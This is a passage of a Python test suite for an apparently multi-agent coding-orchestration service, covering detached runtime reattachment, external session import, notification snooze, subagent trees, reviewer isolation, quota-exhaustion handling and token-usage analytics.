            agent = await task_repo.create_agent(
                tx, project_id=project.id, profile_id="default@1", logical_name="worker-det"
            )
            task = await task_repo.create_task(
                tx,
                project_id=project.id,
                contract=TaskContract(
                    id=task_id,
                    workflow_run_id=run.id,
                    title="Detached Task",
                    objective="Survive restart",
                    scope=TaskScope(
                        workspace_mode=WorkspaceMode.READ_ONLY,
                        write_paths=("src/**",),
                    ),
                ),
            )
            task = await task_repo.update_task_status(
                tx,
                task.id,
                expected_version=task.version,
                status=TaskStatus.RECONCILING,
                last_error_code="LEASE_EXPIRED",
            )
            att = await task_repo.create_attempt(
                tx,
                task_id=task.id,
                agent_id=agent.id,
                attempt_no=1,
                base_sha=base_sha,
                lease_generation=3,
                deadline_at=datetime.now(UTC) + timedelta(minutes=10),
            )
            att = await task_repo.update_attempt_state(
                tx,
                att.id,
                state=AttemptState.RECONCILING,
                failure_code="LEASE_EXPIRED",
            )
            lease = await lease_repo.acquire_lease(
                tx,
                resource_type=LeaseResourceType.ATTEMPT.value,
                resource_key=task.id,
                owner_id=att.id,
                ttl_seconds=60,
            )
            # Advance lease to generation 3 and RECONCILING state.
            await tx.execute(
                "UPDATE leases SET generation = 3, state = 'RECONCILING' WHERE id = ?",
                (lease.id,),
            )
            await lease_repo.create_path_reservations(
                tx,
                lease_id=lease.id,
                run_id=run.id,
                task_id=task.id,
                attempt_id=att.id,
                repo_identity=project.repo_identity,
                scopes=("src/**",),
                access_mode="write",
            )
            await rt_repo.create_runtime_host(
                tx,
                host_id=host_id,
                mode=RuntimeHostMode.DETACHED_SOCKET,
                binary_version=manifest.codex.pinned_version,
                protocol_fingerprint=manifest.codex.schema_fingerprint,
                pid=os.getpid(),
                socket_path=str(socket_path),
                ownership_nonce="nonce_det",
                account_scope=account_scope,
                process_start_time_ticks="12345",
            )
            conn3 = await rt_repo.create_connection(
                tx, runtime_host_id=host_id, connection_generation=3
            )
            thr = await rt_repo.upsert_thread(
                tx,
                runtime_host_ref=host_id,
                account_scope=account_scope,
                codex_thread_id=codex_thread_id,
            )
            await rt_repo.bind_thread(tx, attempt_id=att.id, thread_id=thr.id, generation=3)
            trn = await rt_repo.create_turn(
                tx,
                thread_id=thr.id,
                attempt_id=att.id,
                codex_turn_id=codex_turn_id,
                input_hash="sha256:det",
            )
            await rt_repo.update_turn_status(
                tx, trn.id, raw_status="inProgress", normalized_status=TurnStatus.IN_PROGRESS
            )
            now_ms = int(datetime.now(UTC).timestamp() * 1000)
            old_apr_id = new_ulid("apr")
            await tx.execute(
                """
                INSERT INTO approvals (
                    id, connection_ref, connection_generation, native_request_id,
                    occurrence_id, thread_id, turn_id, item_id, method, command, cwd,
                    available_decisions_json, state, decision, decision_json,
                    policy_decision_id, reason, expires_at_ms, created_at_ms, resolved_at_ms
                ) VALUES (?, ?, 3, 'req_replay_42', 'occ_old_3', ?, ?, 'itm_replay',
                          'item/commandExecution/requestApproval', 'pytest -q', ?,
                          '["accept","decline"]', 'PENDING', NULL, NULL, NULL, NULL, NULL, ?, NULL)
                """,
                (old_apr_id, conn3.id, thr.id, trn.id, str(repo_path), now_ms),
            )

    async with unix_serve(_ws_handler, path=str(socket_path)):
        os.chmod(socket_path, 0o600)
        pairing_urls: list[str] = []
        cfg = DiacheirisiConfig(runtime=RuntimeConfig(host_mode=RuntimeHostMode.DETACHED_SOCKET))
        app = create_app(cfg, data_dir=data_dir, pairing_url_callback=pairing_urls.append)
        async with app.router.lifespan_context(app):
            ctx = cast("AppContext", app.state.ctx)
            # Reused host_id and incremented generation = max_gen + 1 = 4.
            assert ctx.runtime_service.runtime_host_id == host_id
            assert ctx.runtime_service.connection_generation == 4
            assert ctx.runtime_service.detached_reattached is True
            assert ctx.runtime_service.runtime_identity.startswith("codex-detached-socket")

            # Wait briefly for replayed approval on generation 4 to arrive and cancel old UNKNOWN.
            deadline = asyncio.get_running_loop().time() + 5.0
            while asyncio.get_running_loop().time() < deadline:
                aprs = await ctx.approvals_repo.list_approvals()
                if any(
                    a.connection_generation == 4 and a.state is ApprovalState.PENDING for a in aprs
                ):
                    break
                await asyncio.sleep(0.02)

            att_after = await ctx.tasks.get_attempt(att.id)
            task_after = await ctx.tasks.get_task(task.id)
            assert att_after is not None
            assert att_after.state is AttemptState.ACTIVE
            assert att_after.failure_code is None
            assert att_after.lease_generation == 4
            assert task_after is not None
            assert task_after.status is TaskStatus.RUNNING
            assert task_after.last_error_code is None

            # Path reservation preserved across lease reactivation.
            res_list = await ctx.leases_repo.list_active_path_reservations(f"{repo_path}/.git")
            assert len(res_list) == 1

            # Superseded old approval was marked CANCELLED when gen-4 replay arrived.
            aprs_after = await ctx.approvals_repo.list_approvals()
            old_row = next(a for a in aprs_after if a.id == old_apr_id)
            new_row = next(a for a in aprs_after if a.connection_generation == 4)
            assert old_row.state is ApprovalState.CANCELLED
            assert new_row.state is ApprovalState.PENDING
            assert call_order.index("thread/read") < call_order.index("thread/resume")


# Verify IMPORTED/OBSERVED external sessions (AC-33), OS notification snooze, and subagent tree.
async def test_external_sessions_notifications_snooze_and_subagent_tree(
    tmp_path: Path,
) -> None:
    logs_root = tmp_path / "codex_sessions" / "2026" / "07" / "01"
    logs_root.mkdir(parents=True)
    (logs_root / "rollout-obs.jsonl").write_text(
        "\n".join(
            [
                json.dumps(
                    {
                        "type": "session_meta",
                        "timestamp": "2026-07-01T08:00:00Z",
                        "payload": {"id": "obs_ext_1", "cwd": "/tmp/obs", "title": "Observed CLI"},
                    }
                ),
                json.dumps(
                    {
                        "type": "event_msg",
                        "timestamp": "2026-07-01T08:00:05Z",
                        "payload": {"type": "task_started", "turn_id": "obs_trn_1"},
                    }
                ),
                json.dumps(
                    {
                        "type": "event_msg",
                        "timestamp": "2026-07-01T08:00:10Z",
                        "payload": {
                            "type": "token_count",
                            "info": {
                                "total_token_usage": {
                                    "input_tokens": 250,
                                    "cached_input_tokens": 50,
                                    "output_tokens": 25,
                                    "total_tokens": 275,
                                }
                            },
                        },
                    }
                ),
                json.dumps(
                    {
                        "type": "event_msg",
                        "timestamp": "2026-07-01T08:00:12Z",
                        "payload": {"type": "task_complete", "turn_id": "obs_trn_1"},
                    }
                ),
            ]
        )
        + "\n",
        encoding="utf-8",
    )

    ext_snap = ThreadSnapshot(
        ref=ThreadRef(
            runtime_identity="codex-fake",
            account_scope="acct_fake_01",
            thread_id="imp_ext_1",
            connection_generation=1,
        ),
        status="idle",
        cwd="/tmp/imp",
        turns=(
            TurnSummary(
                turn_id="imp_trn_1",
                status="completed",
                items=(
                    {
                        "type": "tokenUsage",
                        "tokenUsage": {
                            "last": {
                                "inputTokens": 300,
                                "cachedInputTokens": 100,
                                "outputTokens": 40,
                                "totalTokens": 340,
                            }
                        },
                    },
                ),
            ),
        ),
    )
    adapter = FakeReplayAdapter(external_threads=[ext_snap])
    cfg = DiacheirisiConfig(
        runtime=RuntimeConfig(
            allow_observed_sessions=True,
            observed_logs_root=str(logs_root.parent.parent.parent),
        ),
        monitoring=MonitoringConfig(os_notifications_enabled=True),
    )
    pairing_urls: list[str] = []
    app = create_app(
        cfg,
        adapter=adapter,
        data_dir=tmp_path / "data",
        pairing_url_callback=pairing_urls.append,
    )
    async with (
        app.router.lifespan_context(app),
        httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8765",
        ) as client,
    ):
        await _pair_client(client, pairing_urls)
        ctx = cast("AppContext", app.state.ctx)

        # 1. IMPORTED + OBSERVED external sessions (AC-33).
        imp = await client.post(
            "/api/v1/runtime/import-threads",
            headers={"Idempotency-Key": "p4-imp"},
            json={"limit": 10},
        )
        assert imp.status_code == 200
        assert len(imp.json()["sessions"]) == 1

        poll = await client.post(
            "/api/v1/runtime/observed/poll",
            headers={"Idempotency-Key": "p4-obs"},
        )
        assert poll.status_code == 200
        assert poll.json()["sessionsObserved"] == 1

        ext_list = await client.get("/api/v1/sessions/external")
        assert ext_list.status_code == 200
        sessions = ext_list.json()["sessions"]
        assert {s["origin"] for s in sessions} == {
            ExternalSessionOrigin.IMPORTED.value,
            ExternalSessionOrigin.OBSERVED.value,
        }
        for s in sessions:
            assert s["readOnly"] is True
            assert s["includedInManagedQuota"] is False

        obs_id = next(s["id"] for s in sessions if s["origin"] == "OBSERVED")
        detail = await client.get(f"/api/v1/sessions/external/{obs_id}")
        assert detail.status_code == 200
        assert detail.json()["usageSummary"]["totalTokens"] == "275"
        assert len(detail.json()["turns"]) == 1

        # 2. OS notifications snooze suppresses non-critical popups while preserving critical count.
        dispatched_argv: list[list[str]] = []
        ctx.notification_service._notifier_available_getter = lambda: True  # pyright: ignore[reportPrivateUsage]

        async def _fake_runner(argv: list[str]) -> bool:
            dispatched_argv.append(argv)
            return True

        ctx.notification_service._notify_runner = _fake_runner  # pyright: ignore[reportPrivateUsage]

        async with ctx.db.write_tx() as tx:
            crit_alert = await ctx.alerts_repo.upsert_alert(
                tx,
                fingerprint="fp_ntf_crit",
                detector_key=DetectorKey.UNEXPECTED_CHANGE,
                detector_version="detectors-v1",
                target_ref="ws_1",
                severity=AlertSeverity.CRITICAL,
                confidence="high",
                title="Crit alert",
                summary="Critical failure",
            )
            warn_alert = await ctx.alerts_repo.upsert_alert(
                tx,
                fingerprint="fp_ntf_warn",
                detector_key=DetectorKey.NO_PROGRESS,
                detector_version="detectors-v1",
                target_ref="att_1",
                severity=AlertSeverity.WARNING,
                confidence="low",
                title="Warn alert",
                summary="Warning",
            )

        snooze_resp = await client.post(
            "/api/v1/notifications/snooze",
            headers={"Idempotency-Key": "p4-snooze-on"},
            json={"minutes": 30},
        )
        assert snooze_resp.status_code == 200
        assert snooze_resp.json()["snoozedUntil"] is not None
        assert snooze_resp.json()["openCriticalCount"] == 1

        ntf_warn = await ctx.notification_service.notify_for_alert(warn_alert)
        assert ntf_warn is not None
        assert ntf_warn.dispatched_os is False
        assert ntf_warn.suppressed_reason == "snoozed"

        ntf_crit = await ctx.notification_service.notify_for_alert(crit_alert)
        assert ntf_crit is not None
        assert ntf_crit.dispatched_os is True
        assert len(dispatched_argv) == 1

        unsnooze = await client.post(
            "/api/v1/notifications/snooze",
            headers={"Idempotency-Key": "p4-snooze-off"},
            json={"minutes": 0},
        )
        assert unsnooze.status_code == 200
        assert unsnooze.json()["snoozedUntil"] is None

        # 3. Native subagent tree (/threads/{id}/tree) verified vs unobserved work (AC-05).
        host_id = ctx.runtime_service.runtime_host_id
        assert host_id is not None
        async with ctx.db.write_tx() as tx:
            root_thr = await ctx.runtime_repo.upsert_thread(
                tx,
                runtime_host_ref=host_id,
                account_scope="acct_fake_01",
                codex_thread_id="codex_root_tree",
                agent_path="root",
                depth=0,
                completeness=SessionCompleteness.COMPLETE.value,
                usage_scope=UsageScopeKind.INCLUDES_DESCENDANTS.value,
            )
            await ctx.runtime_repo.upsert_thread(
                tx,
                runtime_host_ref=host_id,
                account_scope="acct_fake_01",
                codex_thread_id="codex_child_tree",
                parent_thread_id=root_thr.id,
                agent_path="root/sub-1",
                depth=1,
                parent_relation_source="subAgentActivity",
                completeness=SessionCompleteness.COMPLETE.value,
                usage_scope=UsageScopeKind.SELF_ONLY.value,
            )
            unverified_root = await ctx.runtime_repo.upsert_thread(
                tx,
                runtime_host_ref=host_id,
                account_scope="acct_fake_01",
                codex_thread_id="codex_unverified_tree",
                agent_path="root",
                depth=0,
                completeness=SessionCompleteness.PARTIAL.value,
                usage_scope=UsageScopeKind.UNKNOWN_OVERLAP.value,
            )

        tree_ok = await client.get(f"/api/v1/threads/{root_thr.id}/tree")
        assert tree_ok.status_code == 200
        assert tree_ok.json()["unobservedDelegatedWork"] is False
        assert tree_ok.json()["usageScope"] == "includes_descendants"
        assert len(tree_ok.json()["root"]["children"]) == 1
        assert tree_ok.json()["root"]["children"][0]["parentRelationSource"] == "subAgentActivity"

        tree_gap = await client.get(f"/api/v1/threads/{unverified_root.id}/tree")
        assert tree_gap.status_code == 200
        assert tree_gap.json()["unobservedDelegatedWork"] is True
        assert tree_gap.json()["usageScope"] == "unknown_overlap"


# Verify G-06 PlannerService & ReviewerService isolate read-only turns on agents.enabled=false.
async def test_g06_planner_and_reviewer_isolate_agents_enabled_false_on_native_host(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    repo_path = tmp_path / "repo"
    base_sha = _init_git_repo(repo_path)
    manifest = load_compat_manifest()
    caps = build_runtime_capabilities(
        runtime_version=manifest.codex.pinned_version,
        schema_fingerprint=manifest.codex.schema_fingerprint,
        host_mode=RuntimeHostMode.STDIO_CHILD,
        manifest=manifest,
    )

    main_started_threads: list[ThreadSpec] = []
    isolated_adapters: list[StdioCodexAdapter] = []
    event_queues: dict[int, asyncio.Queue[RuntimeEvent]] = {}

    orig_init = StdioCodexAdapter.__init__

    def _spy_init(self: StdioCodexAdapter, **kwargs: object) -> None:
        orig_init(self, **kwargs)  # type: ignore[arg-type]
        event_queues[id(self)] = asyncio.Queue()

    async def _fake_connect(self: StdioCodexAdapter) -> RuntimeCapabilities:
        self._capabilities = caps  # pyright: ignore[reportPrivateUsage]
        self._account = AccountSummary(  # pyright: ignore[reportPrivateUsage]
            authenticated=True,
            auth_type="chatgpt",
            account_scope="acct_g06",
            plan_type="team",
            requires_openai_auth=True,
        )
        self._transport.connected = True  # pyright: ignore[reportPrivateUsage]
        self._transport.generation = 1  # pyright: ignore[reportPrivateUsage]
        if self._disable_native_delegation:  # pyright: ignore[reportPrivateUsage]
            isolated_adapters.append(self)
        return caps

    async def _fake_disconnect(self: StdioCodexAdapter) -> None:
        self._transport.connected = False  # pyright: ignore[reportPrivateUsage]
        q = event_queues[id(self)]
        q.put_nowait(
            RuntimeEvent(
                connection_generation=1,
                method="runtime/eof",
                kind="eof",
                received_at=datetime.now(UTC),
                payload={},
            )
        )

    async def _fake_health(self: StdioCodexAdapter) -> RuntimeHealth:
        return RuntimeHealth(
            healthy=self._transport.connected,  # pyright: ignore[reportPrivateUsage]
            host_mode=RuntimeHostMode.STDIO_CHILD,
            status="healthy" if self._transport.connected else "disconnected",  # pyright: ignore[reportPrivateUsage]
            binary_version=manifest.codex.pinned_version,
            connection_generation=1,
        )

    async def _fake_account(_self: StdioCodexAdapter) -> AccountSummary:
        return AccountSummary(
            authenticated=True,
            auth_type="chatgpt",
            account_scope="acct_g06",
            plan_type="team",
            requires_openai_auth=True,
        )

    async def _fake_rate_limits(_self: StdioCodexAdapter) -> None:
        return None

    async def _fake_events(self: StdioCodexAdapter) -> object:
        q = event_queues[id(self)]
        while True:
            ev = await q.get()
            yield ev
            if ev.kind == "eof":
                return

    async def _fake_start_thread(self: StdioCodexAdapter, spec: ThreadSpec) -> ThreadRef:
        if not self._disable_native_delegation:  # pyright: ignore[reportPrivateUsage]
            main_started_threads.append(spec)
        return ThreadRef(
            runtime_identity=self.runtime_identity,
            account_scope="acct_g06",
            thread_id=new_ulid("thr"),
            connection_generation=1,
        )

    async def _fake_start_turn(
        self: StdioCodexAdapter, ref: ThreadRef, turn_input: TurnInput
    ) -> TurnRef:
        turn_id = new_ulid("trn")
        schema_title = turn_input.output_schema.get("title") if turn_input.output_schema else None
        if schema_title == "PlannerProposalSchema":
            out_json = PlannerProposalSchema(
                template_used=TemplateCategory.FEATURE,
                workflow=WorkflowDefinition(
                    name="g06-plan",
                    policy=WorkflowPolicy(approval_profile=ApprovalProfile.BALANCED),
                    tasks=(
                        WorkflowTaskTemplate(
                            logical_key="t1",
                            title="Task 1",
                            objective="Do work",
                            scope=TaskScope(workspace_mode=WorkspaceMode.READ_ONLY),
                        ),
                    ),
                ),
                estimates=PlannerEstimate(
                    max_parallel_writers=1,
                    total_attempts_budget=2,
                    total_turns_budget=4,
                ),
            ).model_dump_json(by_alias=True)
        else:
            out_json = json.dumps({"summary": "Clean review", "findings": []})

        q = event_queues[id(self)]
        q.put_nowait(
            RuntimeEvent(
                connection_generation=1,
                method="item/completed",
                kind="notification",
                received_at=datetime.now(UTC),
                thread_id=ref.thread_id,
                turn_id=turn_id,
                payload={"params": {"item": {"type": "agentMessage", "text": out_json}}},
            )
        )
        q.put_nowait(
            RuntimeEvent(
                connection_generation=1,
                method="turn/completed",
                kind="notification",
                received_at=datetime.now(UTC),
                thread_id=ref.thread_id,
                turn_id=turn_id,
                payload={"params": {"turn": {"id": turn_id, "status": "completed"}}},
            )
        )
        return TurnRef(thread=ref, turn_id=turn_id)

    monkeypatch.setattr(StdioCodexAdapter, "__init__", _spy_init)
    monkeypatch.setattr(StdioCodexAdapter, "connect", _fake_connect)
    monkeypatch.setattr(StdioCodexAdapter, "disconnect", _fake_disconnect)
    monkeypatch.setattr(StdioCodexAdapter, "health", _fake_health)
    monkeypatch.setattr(StdioCodexAdapter, "account_info", _fake_account)
    monkeypatch.setattr(StdioCodexAdapter, "read_rate_limits", _fake_rate_limits)
    monkeypatch.setattr(StdioCodexAdapter, "events", _fake_events)
    monkeypatch.setattr(StdioCodexAdapter, "start_thread", _fake_start_thread)
    monkeypatch.setattr(StdioCodexAdapter, "start_turn", _fake_start_turn)

    main_adapter = StdioCodexAdapter(enable_native_delegation=True, probe_schema_on_connect=False)
    cfg = DiacheirisiConfig(
        multi_agent=MultiAgentConfig(
            default_mode="hybrid",
            native_delegation_default=True,
        )
    )
    pairing_urls: list[str] = []
    app = create_app(
        cfg,
        adapter=main_adapter,
        data_dir=tmp_path / "data",
        pairing_url_callback=pairing_urls.append,
    )
    async with (
        app.router.lifespan_context(app),
        httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8765",
        ) as client,
    ):
        await _pair_client(client, pairing_urls)
        ctx = cast("AppContext", app.state.ctx)
        proj = await _create_trusted_project(client, repo_path, key_prefix="p4-g06")

        draft = await client.post(
            "/api/v1/runs/draft",
            headers={"Idempotency-Key": "p4-g06-draft"},
            json={"projectId": proj["id"], "goalRequest": "Plan under G-06 isolation"},
        )
        assert draft.status_code == 201
        run_id = str(draft.json()["run"]["id"])

        gen = await client.post(
            f"/api/v1/runs/{run_id}/plan/generate",
            headers={"Idempotency-Key": "p4-g06-gen"},
            json={},
        )
        assert gen.status_code == 200

        gate_rec = await ctx.reviewer_service.run_review(
            project_id=str(proj["id"]),
            run_id=run_id,
            worktree_path=repo_path,
            base_sha=base_sha,
            candidate_sha=base_sha,
            objective="Independent review under G-06 isolation",
        )
        assert gate_rec.result == GateResult.PASS
        assert main_started_threads == []
        assert len(isolated_adapters) >= 1
        assert all(
            adp._disable_native_delegation is True  # pyright: ignore[reportPrivateUsage]
            for adp in isolated_adapters
        )


# Verify upstream quota/429 RPC error triggers RuntimeService.mark_quota_exhausted_from_rpc.
async def test_upstream_429_quota_rpc_error_marks_quota_exhausted_immediately(
    tmp_path: Path,
) -> None:
    repo_path = tmp_path / "repo"
    _init_git_repo(repo_path)

    class _QuotaErrorAdapter(FakeReplayAdapter):
        async def start_turn(self, ref: ThreadRef, turn_input: TurnInput) -> TurnRef:
            _ = ref, turn_input
            raise RateLimitedError("429 Too Many Requests: usage quota exceeded")

    pairing_urls: list[str] = []
    app = create_app(
        DiacheirisiConfig(),
        adapter=_QuotaErrorAdapter(),
        data_dir=tmp_path / "data",
        pairing_url_callback=pairing_urls.append,
    )
    async with (
        app.router.lifespan_context(app),
        httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8765",
        ) as client,
    ):
        await _pair_client(client, pairing_urls)
        ctx = cast("AppContext", app.state.ctx)
        proj = await _create_trusted_project(client, repo_path, key_prefix="p4-q429")

        task = (
            await client.post(
                f"/api/v1/projects/{proj['id']}/tasks",
                headers={"Idempotency-Key": "p4-q429-task"},
                json={"title": "Quota RPC Task", "objective": "Trigger 429 on turn/start"},
            )
        ).json()
        disp = await client.post(
            f"/api/v1/tasks/{task['id']}/actions",
            headers={"Idempotency-Key": "p4-q429-disp", "If-Match": str(task["version"])},
            json={"action": "dispatch"},
        )
        assert disp.status_code in {429, 503}
        assert ctx.runtime_service.is_quota_exhausted is True

        # Also verify direct mark_quota_exhausted_from_rpc sets reset hint & surfaces QUOTA.
        reset_at = datetime.now(UTC) + timedelta(minutes=15)
        ctx.runtime_service.mark_quota_exhausted_from_rpc(reset_at=reset_at)
        rt = (await client.get("/api/v1/runtime")).json()
        assert rt["quotaResetAt"] is not None
        task_after = (await client.get(f"/api/v1/tasks/{task['id']}")).json()
        assert BlockingReason.QUOTA.value in task_after["blockingReasons"]


# Verify failed turn with quota/429 error triggers mark_quota_exhausted_from_rpc immediately.
async def test_failed_turn_quota_event_marks_quota_exhausted_immediately(
    tmp_path: Path,
) -> None:
    repo_path = tmp_path / "repo"
    _init_git_repo(repo_path)

    class _FailedQuotaTurnAdapter(FakeReplayAdapter):
        async def start_turn(self, ref: ThreadRef, turn_input: TurnInput) -> TurnRef:
            _ = turn_input
            turn_id = new_ulid("trn")
            now = datetime.now(UTC)
            self._events.put_nowait(
                RuntimeEvent(
                    connection_generation=ref.connection_generation,
                    method="turn/started",
                    kind="notification",
                    received_at=now,
                    thread_id=ref.thread_id,
                    turn_id=turn_id,
                    payload={"params": {"threadId": ref.thread_id, "turn": {"id": turn_id}}},
                )
            )
            self._events.put_nowait(
                RuntimeEvent(
                    connection_generation=ref.connection_generation,
                    method="turn/completed",
                    kind="notification",
                    received_at=now,
                    thread_id=ref.thread_id,
                    turn_id=turn_id,
                    payload={
                        "params": {
                            "threadId": ref.thread_id,
                            "turn": {
                                "id": turn_id,
                                "status": "failed",
                                "error": {
                                    "message": "429 Too Many Requests: insufficient_quota",
                                    "codexErrorInfo": "UsageLimitExceeded",
                                },
                            },
                        }
                    },
                )
            )
            return TurnRef(thread=ref, turn_id=turn_id)

    pairing_urls: list[str] = []
    app = create_app(
        DiacheirisiConfig(),
        adapter=_FailedQuotaTurnAdapter(),
        data_dir=tmp_path / "data",
        pairing_url_callback=pairing_urls.append,
    )
    async with (
        app.router.lifespan_context(app),
        httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8765",
        ) as client,
    ):
        await _pair_client(client, pairing_urls)
        ctx = cast("AppContext", app.state.ctx)
        proj = await _create_trusted_project(client, repo_path, key_prefix="p4-qfail")

        task = (
            await client.post(
                f"/api/v1/projects/{proj['id']}/tasks",
                headers={"Idempotency-Key": "p4-qfail-task"},
                json={"title": "Failed Quota Task", "objective": "Fail turn with 429 quota"},
            )
        ).json()
        disp = await client.post(
            f"/api/v1/tasks/{task['id']}/actions",
            headers={"Idempotency-Key": "p4-qfail-disp", "If-Match": str(task["version"])},
            json={"action": "dispatch"},
        )
        assert disp.status_code == 200

        deadline = asyncio.get_running_loop().time() + 5.0
        while asyncio.get_running_loop().time() < deadline:
            if ctx.runtime_service.is_quota_exhausted:
                break
            await asyncio.sleep(0.02)
        assert ctx.runtime_service.is_quota_exhausted is True
        task_after = (await client.get(f"/api/v1/tasks/{task['id']}")).json()
        assert BlockingReason.QUOTA.value in task_after["blockingReasons"]


# Verify start + steer prompt history, aggregates, and analytics do not drop or double-count.
async def test_ac55_steered_turn_prompt_history_and_analytics_no_drop_no_double_count(
    tmp_path: Path,
) -> None:
    repo_path = tmp_path / "repo"
    _init_git_repo(repo_path)
    pairing_urls: list[str] = []
    adapter = FakeReplayAdapter(
        scripts=[
            FakeTurnScript(
                approval_required=True,
                usage_steps=(
                    FakeUsageStep(input_tokens=600, cached_input_tokens=300, output_tokens=60),
                ),
            )
        ]
    )
    app = create_app(
        DiacheirisiConfig(),
        adapter=adapter,
        data_dir=tmp_path / "data",
        pairing_url_callback=pairing_urls.append,
    )
    async with (
        app.router.lifespan_context(app),
        httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app),
            base_url="http://127.0.0.1:8765",
        ) as client,
    ):
        await _pair_client(client, pairing_urls)
        ctx = cast("AppContext", app.state.ctx)
        proj = await _create_trusted_project(client, repo_path, key_prefix="p4-steer")

        task = (
            await client.post(
                f"/api/v1/projects/{proj['id']}/tasks",
                headers={"Idempotency-Key": "p4-steer-task"},
                json={"title": "Steered Analytics Task", "objective": "Verify steer sharing"},
            )
        ).json()
        disp = await client.post(
            f"/api/v1/tasks/{task['id']}/actions",
            headers={"Idempotency-Key": "p4-steer-disp", "If-Match": str(task["version"])},
            json={"action": "dispatch"},
        )
        assert disp.status_code == 200
        att = await ctx.tasks.get_active_attempt_for_task(str(task["id"]))
        assert att is not None
        att_id = att.id

        deadline = asyncio.get_running_loop().time() + 5.0
        while asyncio.get_running_loop().time() < deadline:
            aprs = (await client.get("/api/v1/approvals?state=PENDING")).json()["approvals"]
            if aprs:
                break
            await asyncio.sleep(0.02)
        att_json = (await client.get(f"/api/v1/attempts/{att_id}")).json()
        turn_id = str(att_json["activeTurnId"])

        steer_resp = await client.post(
            f"/api/v1/attempts/{att_id}/steer",
            headers={"Idempotency-Key": "p4-steer-call"},
            json={"expectedTurnId": turn_id, "prompt": "Focus on edge cases"},
        )
        assert steer_resp.status_code == 200

        aprs = (await client.get("/api/v1/approvals?state=PENDING")).json()["approvals"]
        await client.post(
            f"/api/v1/approvals/{aprs[0]['id']}/decision",
            headers={"Idempotency-Key": "p4-steer-allow"},
            json={"decision": "allow_once", "reason": "proceed"},
        )
        deadline = asyncio.get_running_loop().time() + 5.0
        while asyncio.get_running_loop().time() < deadline:
            cur_att = await ctx.tasks.get_attempt(att_id)
            if cur_att is not None and cur_att.state is AttemptState.EXECUTION_ENDED:
                break
            await asyncio.sleep(0.02)

        # AC-52: turn_usage still marks sharedTurnUsage=True on /api/v1/usage/turns.
        turns_resp = (await client.get("/api/v1/usage/turns")).json()
        assert len(turns_resp["records"]) == 1
        assert turns_resp["records"][0]["sharedTurnUsage"] is True

        # AC-55: /usage/prompts counts the turn ONCE (start=False, steer=True).
        hist = (await client.get("/api/v1/usage/prompts?sortBy=time&sortDir=asc")).json()
        assert len(hist["rows"]) == 2
        start_row, steer_row = hist["rows"]
        assert start_row["inputKind"] == "start"
        assert start_row["sharedTurnUsage"] is False
        assert steer_row["inputKind"] == "steer"
        assert steer_row["sharedTurnUsage"] is True
        assert steer_row["sharedWithRowNumber"] == start_row["rowNumber"]
        assert hist["knownSubtotal"]["totalTokens"] == "660"
        assert hist["knownSubtotal"]["weightedCacheHitRate"] == pytest.approx(0.5)
        assert hist["coverage"]["fullTurns"] == 1
        assert hist["coverage"]["totalTurns"] == 1

        # /usage/aggregates & /analytics also count the steered turn ONCE.
        agg = (await client.get("/api/v1/usage/aggregates?groupBy=agent")).json()
        assert agg["knownTotals"]["totalTokens"] == "660"
        assert agg["knownTotals"]["weightedCacheHitRate"] == pytest.approx(0.5)
        ana = (await client.get("/api/v1/analytics?window=7d")).json()
        assert len(ana["turnBars"]) == 1
        assert ana["byAgent"][0]["totals"]["totalTokens"] == "660"
        assert ana["byAgent"][0]["totals"]["weightedCacheHitRate"] == pytest.approx(0.5)
